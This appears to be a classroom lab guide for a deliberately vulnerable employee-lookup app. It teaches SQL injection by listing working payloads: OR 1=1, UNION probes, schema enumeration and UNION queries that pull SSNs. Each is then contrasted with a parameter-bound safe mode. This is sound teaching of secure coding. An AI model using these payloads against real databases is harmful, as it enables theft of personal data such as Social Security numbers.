# Try It Out

Example payloads to paste in **You Try** (main menu → **7**). Pick **unsafe mode** first, then retry the same input in **safe mode** and compare.

**Tips**

- Paste the whole line into **Enter EmployeeID:** — no quotes around it.
- The app’s query returns **two columns** (`FirstName`, `LastName`). A `UNION SELECT` must also return **exactly two** expressions.
- Watch the colored output: original query → your input → final SQL → results.

---

## Warm-up

### Normal lookup

```
1
```

You should get one employee’s first and last name — nothing else.

### Does the input change the query?

```
2
```

Try a few valid IDs (`1`, `2`, `3`). Then try something that is **not** a number, like:

```
abc
```

Look at the **final SQL** line. Your input is glued directly onto the query with no escaping.

---

## Classic injection (same columns only)

These change *how many rows* come back, but still only show **FirstName** and **LastName**:

```
1 OR 1=1
```

```
-1 OR 1=1
```

Notice: you may get many rows, but you still cannot see columns the app never selected (like SSN) with these alone.

---

## Prove UNION works

Use a fake `EmployeeID` (`-1`) so the first part of the query matches nothing, then add a second `SELECT`:

```
-1 UNION SELECT 'injected', 'proof' FROM Employees WHERE EmployeeID=1
```

You should see an extra row with the literal strings `injected` and `proof`. That means your input became part of the SQL.

---

## Discover what’s in the table

The app never mentions other columns. Try asking the database directly:

```
-1 UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_schema = DATABASE() AND table_name = 'Employees'
```

Scroll the results — look for column names you did not expect.

---

## Pull back a sensitive column

Once you know a column name, you can put it in the first slot of a `UNION SELECT` (it will still display under the **FirstName** label):

```
1 UNION SELECT SSN, LastName FROM Employees WHERE EmployeeID=2
```

Try employee 3, 4, etc. by changing `EmployeeID=2`.

### Optional — all rows at once

```
-1 UNION SELECT SSN, LastName FROM Employees
```

---

## Compare: safe mode

Open **You Try** again, pick **safe mode**, and paste your best attack from above — for example:

```
1 UNION SELECT SSN, LastName FROM Employees WHERE EmployeeID=2
```

The same string is sent, but it is **bound as data**, not executed as SQL. You should not get the leaked SSN row.

---

## Challenges

Try these on your own before peeking at the examples above.

1. Get **two** employees to show up using only `OR` logic (no `UNION`).
2. Use `UNION` to display your own name: `'YourName'` and `'YourLastName'` as the two columns.
3. Find every column on `Employees` whose name contains the letter `S`.
4. Exfiltrate employee **5**’s SSN using `UNION`.
5. Run your successful Step 4 payload in **safe mode** — explain why it fails.

---

## Ethics

Use only the training database your instructor provides. Do not run these techniques against real applications or systems you do not own.
